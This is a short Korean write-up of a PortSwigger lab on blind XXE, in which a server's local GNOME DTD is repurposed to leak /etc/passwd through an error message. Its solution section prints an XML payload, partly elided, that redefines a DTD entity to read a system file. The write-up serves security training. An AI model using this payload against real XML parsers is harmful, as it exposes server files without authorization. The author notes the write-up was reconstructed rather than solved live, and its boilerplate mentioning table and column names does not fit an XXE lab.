# 로컬 DTD를 재활용해 데이터를 가져오는 XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

외부 DTD 로드가 막힘. 서버에 이미 있는 로컬 DTD를 재활용.

## 풀이

GNOME 등 흔한 로컬 DTD를 찾아 그 안의 엔티티를 재정의해 에러로 파일 유출.

```
<!DOCTYPE x [
 <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
 <!ENTITY % ISOamso '<!ENTITY &#x25; file SYSTEM "file:///etc/passwd"><!ENTITY &#x25; eval "...">%eval;%err;'>
 %local_dtd; ]>
```

## 포인트

- 고급 랩. 존재하는 로컬 DTD 경로와 재정의 가능한 엔티티를 찾아야 한다.
